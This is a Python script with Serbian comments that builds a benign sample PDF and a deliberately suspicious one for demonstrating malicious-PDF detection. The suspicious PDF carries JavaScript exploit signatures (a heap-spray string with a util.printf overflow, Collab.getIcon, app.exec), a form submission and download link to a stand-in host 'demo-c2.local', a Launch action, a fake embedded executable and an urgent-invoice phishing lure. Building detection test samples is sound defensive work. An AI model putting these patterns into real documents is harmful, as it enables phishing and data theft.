"""
Demo PDF generator - kreiranje benignog i malicioznog primera za testiranje.
Maliciozni PDF sadrži SAMO strukturne signature (bez funkcionalnog payloada)
- isključivo za demonstraciju detekcije.
"""

import pikepdf
from pikepdf import Dictionary, Array, Name, String, Stream
from reportlab.pdfgen import canvas
from reportlab.lib.pagesizes import A4
from reportlab.lib.units import cm
from reportlab.lib.colors import HexColor
import io, os

OUTPUT_DIR = os.path.join(os.path.dirname(__file__), "demo_pdfs")
os.makedirs(OUTPUT_DIR, exist_ok=True)


def create_benign_pdf(output_path: str):
    buf = io.BytesIO()
    c = canvas.Canvas(buf, pagesize=A4)
    width, height = A4
    c.setTitle("Godisnji Izvestaj - Primer Benignog Dokumenta")
    c.setAuthor("Kompanija XYZ d.o.o.")
    c.setSubject("Finansijski izvestaj za 2024. godinu")
    c.setCreator("ReportGenerator v2.1")

    c.setFillColor(HexColor("#1a3a5c"))
    c.rect(0, height - 80, width, 80, fill=1, stroke=0)
    c.setFillColor(HexColor("#ffffff"))
    c.setFont("Helvetica-Bold", 22)
    c.drawString(2*cm, height - 45, "KOMPANIJA XYZ d.o.o.")
    c.setFont("Helvetica", 11)
    c.drawString(2*cm, height - 62, "Godisnji izvestaj o poslovanju")

    c.setFillColor(HexColor("#1a3a5c"))
    c.setFont("Helvetica-Bold", 16)
    c.drawString(2*cm, height - 110, "Pregled finansijskih rezultata 2024")

    c.setFillColor(HexColor("#333333"))
    c.setFont("Helvetica", 11)
    lines = [
        "Postovani akcionari i saradnici,",
        "",
        "Sa zadovoljstvom vam predstavljamo rezultate poslovanja za 2024. godinu.",
        "Kompanija je ostvarila rast prihoda od 12.3% u poredenju sa prethodnom godinom.",
        "",
        "Kljucni pokazatelji:",
        "  - Ukupni prihodi: 4.820.000 EUR",
        "  - Neto dobit: 620.000 EUR",
        "  - Broj zaposlenih: 127",
        "  - Trzisno ucesce: 18.4%",
        "",
        "Strategija za 2025. godinu predvida ekspanziju na nova trzista.",
    ]
    y = height - 140
    for line in lines:
        c.drawString(2*cm, y, line)
        y -= 18

    c.setFillColor(HexColor("#1a3a5c"))
    c.setFont("Helvetica-Bold", 13)
    c.drawString(2*cm, y - 15, "Kvartalni pregled prihoda (EUR)")
    headers = ["Kvartal", "Prihod", "Rashod", "Profit"]
    data = [["Q1 2024","1.150.000","890.000","260.000"],
            ["Q2 2024","1.280.000","950.000","330.000"],
            ["Q3 2024","1.190.000","910.000","280.000"],
            ["Q4 2024","1.200.000","870.000","330.000"]]
    table_y = y - 45
    col_x = [2*cm, 2*cm+100, 2*cm+210, 2*cm+320]
    col_widths = [100, 110, 110, 100]
    c.setFillColor(HexColor("#1a3a5c"))
    c.rect(2*cm, table_y, sum(col_widths), 22, fill=1, stroke=0)
    c.setFillColor(HexColor("#ffffff"))
    c.setFont("Helvetica-Bold", 10)
    for i, h in enumerate(headers):
        c.drawString(col_x[i]+5, table_y+6, h)
    for ri, row in enumerate(data):
        ry = table_y - (ri+1)*20
        c.setFillColor(HexColor("#f0f4f8") if ri%2==0 else HexColor("#ffffff"))
        c.rect(2*cm, ry, sum(col_widths), 20, fill=1, stroke=1)
        c.setFillColor(HexColor("#333333"))
        c.setFont("Helvetica", 10)
        for i, val in enumerate(row):
            c.drawString(col_x[i]+5, ry+5, val)

    c.setFillColor(HexColor("#666666"))
    c.setFont("Helvetica", 8)
    c.drawString(2*cm, 1.5*cm, "Kompanija XYZ | Beograd, Srbija | www.kompanija-xyz.rs")
    c.save()
    with open(output_path, "wb") as f:
        f.write(buf.getvalue())
    print(f"[+] Benigni PDF kreiran: {output_path}")


def create_malicious_pdf(output_path: str):
    """
    Edukativni PDF sa strukturnim malware indikatorima.
    Ne sadrži funkcionalni payload - samo signature za detekciju.
    """
    pdf = pikepdf.new()

    # Metadata
    pdf.docinfo["/Creator"] = "Microsoft Word"
    pdf.docinfo["/Producer"] = "Adobe PDF Library"
    pdf.docinfo["/Title"] = "Invoice_2024_URGENT.pdf"
    pdf.docinfo["/Author"] = "payroll@company-secure.xyz"

    # JS 1: util.printf signature (CVE-2008-2992 indikator)
    js1 = pdf.make_indirect(Dictionary(
        Type=Name("/Action"), S=Name("/JavaScript"),
        JS=String('var nop=""; while(nop.length<0x1000){nop+=unescape("%u9090");}; util.printf("%4096.4096d",1);')
    ))

    # JS 2: CVE signature pozivi
    js2 = pdf.make_indirect(Dictionary(
        Type=Name("/Action"), S=Name("/JavaScript"),
        JS=String('try{Collab.getIcon("AAAA");}catch(e){} try{var p=new media.newPlayer(null);}catch(e){} try{app.exec({cPath:"notepad.exe"});}catch(e){}')
    ))

    # JS 3: submitForm / network exfil signature
    js3 = pdf.make_indirect(Dictionary(
        Type=Name("/Action"), S=Name("/JavaScript"),
        JS=String('this.submitForm({cURL:"http://demo-c2.local/collect",cSubmitAs:"HTML"});')
    ))

    # OpenAction -> auto JS
    open_action = pdf.make_indirect(Dictionary(
        Type=Name("/Action"), S=Name("/JavaScript"),
        JS=String('app.alert("Document loading...");')
    ))

    # Launch akcija (structural indicator)
    launch = pdf.make_indirect(Dictionary(
        Type=Name("/Action"), S=Name("/Launch"),
        Win=Dictionary(F=String("notepad.exe"), P=String(""))
    ))

    # Embedded file indicator
    fake_content = pdf.make_stream(b"MZ" + b"\x00"*64)
    embedded = pdf.make_indirect(Dictionary(
        Type=Name("/Filespec"),
        F=String("update.exe"),
        UF=String("update.exe"),
        EF=Dictionary(F=pdf.make_indirect(fake_content))
    ))

    # Stranica
    page_content = pdf.make_stream(
        b"BT /F1 14 Tf 50 750 Td (INVOICE #2024-8847 - URGENT) Tj "
        b"0 -25 Td /F1 11 Tf (Please review attached payment details.) Tj "
        b"0 -20 Td (Click to proceed with secure document viewing.) Tj "
        b"0 -20 Td (Amount Due: $4,850.00  |  Status: OVERDUE) Tj ET"
    )

    page = pdf.make_indirect(Dictionary(
        Type=Name("/Page"),
        MediaBox=Array([0, 0, 612, 792]),
        Contents=page_content,
        Resources=Dictionary(
            Font=Dictionary(F1=Dictionary(
                Type=Name("/Font"), Subtype=Name("/Type1"), BaseFont=Name("/Helvetica")
            ))
        ),
        Annots=Array([pdf.make_indirect(Dictionary(
            Type=Name("/Annot"), Subtype=Name("/Link"),
            Rect=Array([50, 680, 400, 710]),
            A=Dictionary(Type=Name("/Action"), S=Name("/URI"),
                         URI=String("http://demo-c2.local/download/update.exe"))
        ))])
    ))

    # Pages tree
    pages_obj = pdf.make_indirect(Dictionary(
        Type=Name("/Pages"), Kids=Array([page]), Count=1
    ))
    page["/Parent"] = pages_obj

    # Catalog - editujemo direktno pdf.Root
    pdf.Root["/Pages"] = pages_obj
    pdf.Root["/OpenAction"] = open_action
    pdf.Root["/Names"] = Dictionary(
        JavaScript=Dictionary(
            Names=Array([
                String("js_overflow"), js1,
                String("js_cve"),      js2,
                String("js_exfil"),    js3,
            ])
        ),
        EmbeddedFiles=Dictionary(
            Names=Array([String("update.exe"), embedded])
        )
    )
    pdf.Root["/AcroForm"] = Dictionary(
        Fields=Array([]),
        XFA=String("<xfa:data xmlns:xfa='http://www.xfa.org/schema/xfa-data/1.0/'/>")
    )

    pdf.save(output_path)
    print(f"[+] Maliciozni PDF kreiran: {output_path}")


if __name__ == "__main__":
    create_benign_pdf(os.path.join(OUTPUT_DIR, "benign_demo.pdf"))
    create_malicious_pdf(os.path.join(OUTPUT_DIR, "malicious_demo.pdf"))
    print("\nDemo PDF-ovi su kreirani u:", OUTPUT_DIR)
